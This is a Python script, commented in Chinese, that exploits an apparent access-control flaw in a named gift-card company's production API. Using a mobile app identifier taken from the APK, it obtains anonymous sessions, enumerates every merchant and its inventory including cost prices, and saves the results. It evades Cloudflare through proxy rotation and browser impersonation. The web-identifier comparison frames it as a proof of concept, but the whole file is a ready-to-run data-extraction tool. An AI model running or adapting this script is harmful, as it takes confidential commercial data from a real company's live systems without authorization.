#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CardCash production-api 匿名会话枚举（app 标识即授权边界）
- 用移动端硬编码 x-cc-app 取匿名会话，读全量商户目录 + 每商户库存档位（含 cost 成本价）
- 带 Web 端标识做阴性对照，证明「授权只按 app 标识授予」

依赖: pip install curl_cffi  （穿 Cloudflare 交互挑战比 requests 稳）
用法:
  python3 cardcash_anon_merchant_enum.py --proxy http://USER:PASS@HOST:PORT
  python3 cardcash_anon_merchant_enum.py            # 直连（出口 IP 信誉够时）
  python3 cardcash_anon_merchant_enum.py --ids 1-60 # 只跑部分商户库存
"""
import argparse
import json
import sys
import time

try:
    from curl_cffi import requests as creq
    _IMPERSONATE = "chrome124"
except ImportError:
    import requests as creq  # type: ignore
    _IMPERSONATE = None

BASE = "https://production-api.cardcash.com"
APP_MOBILE = "zc4cFWzX5"   # APK 里硬编码的移动端应用标识（claim s=4）
APP_WEB = "g3fzHQ6C3S"     # Web 端应用标识（claim s=1，作阴性对照）
UA = ("Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36")


def new_session(proxy=None):
    kwargs = {}
    if proxy:
        kwargs["proxies"] = {"http": proxy, "https": proxy}
    if _IMPERSONATE:
        return creq.Session(impersonate=_IMPERSONATE, **kwargs)
    return creq.Session(**kwargs)


def get_session(sess, app_id, retries=6, sleep_s=1.5):
    """POST /v3/session {} -> 匿名会话。cookie 名 == app_id。"""
    headers = {
        "x-cc-app": app_id,
        "Content-Type": "application/json",
        "Origin": "https://www.cardcash.com",
        "Referer": "https://www.cardcash.com/",
        "User-Agent": UA,
        "Accept": "application/json",
    }
    last = None
    for i in range(retries):
        try:
            r = sess.post(BASE + "/v3/session", data="{}", headers=headers, timeout=25)
        except Exception as e:      # 网络/代理抖动
            last = repr(e)
            time.sleep(sleep_s)
            continue
        last = "HTTP %s len=%s" % (r.status_code, len(r.content or b""))
        if r.status_code == 200:
            tok = r.cookies.get(app_id) or sess.cookies.get(app_id)
            if not tok:
                # 有些客户端不自动落 cookie，手动从 Set-Cookie 抠
                for c in r.headers.get("set-cookie", "").split(","):
                    if c.strip().startswith(app_id + "="):
                        tok = c.strip().split("=", 1)[1].split(";")[0]
            if tok:
                return tok
        if r.status_code in (403, 503):   # CF 挑战/限流 -> 换 IP 或退避
            time.sleep(sleep_s * 3)
            continue
        time.sleep(sleep_s)
    print("[!] 取会话失败 (%s): %s" % (app_id, last), file=sys.stderr)
    return None


def jwt_claims(tok):
    """仅解 payload 看 claim s（不校验签名）：4=移动端，1=Web。"""
    import base64
    try:
        p = tok.split(".")[1]
        p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception:
        return {}


def api_get(sess, path, app_id, tok):
    headers = {
        "x-cc-app": app_id,
        "Cookie": "%s=%s" % (app_id, tok),
        "Origin": "https://www.cardcash.com",
        "User-Agent": UA,
        "Accept": "application/json",
    }
    return sess.get(BASE + path, headers=headers, timeout=30)


def parse_range(s):
    if not s:
        return None
    if "-" in s:
        a, b = s.split("-", 1)
        return range(int(a), int(b) + 1)
    return [int(s)]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--proxy", default=None, help="http://user:pass@host:port")
    ap.add_argument("--ids", default=None, help="商户 id 范围，如 1-60；默认全量")
    ap.add_argument("--out", default=".", help="输出目录")
    ap.add_argument("--sleep", type=float, default=1.2)
    args = ap.parse_args()

    sess = new_session(args.proxy)

    # ---------- 1) 匿名会话（移动端标识） ----------
    tok = get_session(sess, APP_MOBILE)
    if not tok:
        sys.exit(1)
    cl = jwt_claims(tok)
    print("[+] 移动端匿名会话 s=%s sessionId=%s" % (cl.get("s"), cl.get("sessionId")))

    # ---------- 2) 全量商户目录 ----------
    r = api_get(sess, "/v3/merchants/buy?cache=bust", APP_MOBILE, tok)
    print("[*] /v3/merchants/buy -> %s len=%s" % (r.status_code, len(r.content or b"")))
    merchants = []
    if r.status_code == 200:
        j = r.json()
        merchants = j.get("buyMerchants", []) or []
        print("[+] 商户 %d 家  cardsAvailable=%d  ecodesAvailable=%d" % (
            len(merchants),
            sum(m.get("cardsAvailable") or 0 for m in merchants),
            sum(m.get("ecodesAvailable") or 0 for m in merchants)))
        with open(args.out + "/buy.json", "w", encoding="utf-8") as f:
            json.dump(j, f, ensure_ascii=False)
    else:
        print("[!] body: %s" % (r.content[:200]))

    # ---------- 3) 逐商户库存（含 cost） ----------
    ids = parse_range(args.ids) or [m["id"] for m in merchants if m.get("id")]
    ok = zero = slots = 0
    with open(args.out + "/inv_all.jsonl", "w", encoding="utf-8") as f:
        for i, mid in enumerate(ids, 1):
            rr = api_get(sess, "/v3/merchants/%s/inventory" % mid, APP_MOBILE, tok)
            if rr.status_code == 200:
                try:
                    j = rr.json()
                except Exception:
                    j = {}
                inv = j.get("inventory") or []
                ok += 1
                slots += len(inv)
                q = sum(x.get("qty") or 0 for x in inv)
                if q == 0:
                    zero += 1
                f.write(json.dumps({"merchantId": mid, "name": j.get("name"),
                                    "inventory": inv}, ensure_ascii=False) + "\n")
            else:
                f.write(json.dumps({"merchantId": mid, "http": rr.status_code,
                                    "body": rr.text[:200]}, ensure_ascii=False) + "\n")
            if i % 25 == 0:
                print("[*] %d/%d ... ok=%d slots=%d" % (i, len(ids), ok, slots))
            time.sleep(args.sleep)
    print("[+] 库存: %d 家 200 / %d 条档位 / %d 家 qty=0" % (ok, slots, zero))

    # ---------- 4) 阴性对照：Web 标识 ----------
    wsess = new_session(args.proxy)
    wtok = get_session(wsess, APP_WEB)
    if wtok:
        wcl = jwt_claims(wtok)
        print("[*] Web 端会话 s=%s（应=1）" % wcl.get("s"))
        for p in ("/v3/merchants/buy?cache=bust", "/v3/merchants/%s/inventory" % (list(ids)[0])):
            rr = api_get(wsess, p, APP_WEB, wtok)
            print("[*] 对照 %s -> %s %s" % (p, rr.status_code, (rr.text or "")[:60]))
        rr = wsess.get(BASE + "/v3/merchants/buy?cache=bust",
                       headers={"x-cc-app": APP_WEB, "User-Agent": UA}, timeout=30)
        print("[*] 无 cookie 对照 -> %s %s" % (rr.status_code, (rr.text or "")[:80]))


if __name__ == "__main__":
    main()